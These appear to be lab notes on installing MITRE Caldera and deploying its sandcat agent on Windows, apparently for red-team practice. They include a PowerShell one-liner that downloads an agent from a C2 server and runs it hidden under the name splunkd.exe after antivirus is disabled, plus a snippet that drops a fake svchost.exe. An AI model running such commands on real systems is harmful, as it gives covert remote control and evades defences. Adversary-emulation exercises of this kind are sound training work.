Reference: https://caldera.readthedocs.io/en/latest/Installing-CALDERA.html

# Installation
1. git clone https://github.com/mitre/caldera.git --recursive
2. cd caldera
3. pip3install -r requirements.txt
4. python3 server.py --insecure
<br>💡 We needed to install python3 and python3-pip 
<br>💡 Find password for red in caldera/conf/local.yml

## Login
1. Browse to 127.0.0.1:8888 
2. Username: red
3. Password is located in caldera/conf/local.yml

# How to use Caldera
## Agents
### Agent Install

Agent install is earily similar to wazuh:
1. Click deploy an agent 
2. Choose which OS your agent is on (Windows) 
3. Choose which type of Caldera agent to install (sandcat)
4. Configure the agent's contact to be the c2 server, which is mgmt01 (172.16.150.10) <br>
Reference: https://readthedocs.org/projects/caldera/downloads/pdf/latest/\
![image](https://user-images.githubusercontent.com/71150744/235331353-23d77ee8-38f0-4640-8f93-a7af90a165b7.png)


On the client: 
1. Turn off Windows Anti-virus real-time protection
2. Run the provided command 
<pre>
$server="http://172.16.150.10:8888";$url="$server/file/download";$wc=New-Object System.Net.WebClient;$wc.Headers.add("platform","windows");$wc.Headers.add("file","sandcat.go");$wc.Headers.add("gocat-extensions", "");$data=$wc.DownloadData($url);get-process | ? {$_.modules.filename -like "C:\Users\Public\splunkd.exe"} | stop-process -f;rm -force "C:\Users\Public\splunkd.exe" -ea ignore;[io.file]::WriteAllBytes("C:\Users\Public\splunkd.exe",$data) | Out-Null;Start-Process -FilePath C:\Users\Public\splunkd.exe -ArgumentList "-server $server -group red" -WindowStyle hidden;
</pre>
3. Done!
![image](https://user-images.githubusercontent.com/71150744/235331283-2cbbf8d8-536f-43b9-b3ad-64ce74995f1f.png)

## Abilities

## Adversaries

## Operations


# TTP 1 masquereding built in system executable

`Add-Type -TypeDefinition @'` <br>
`public class Test {` <br>
    `public static void Main(string[] args) {` <br>
        `System.Console.WriteLine("tweet, tweet");` <br>
    `}` <br>
`}` <br>
`'@ -OutputAssembly "$Env:windir\Temp\svchost.exe"` <br>
`Start-Process -FilePath "$Env:windir\Temp\svchost.exe"` 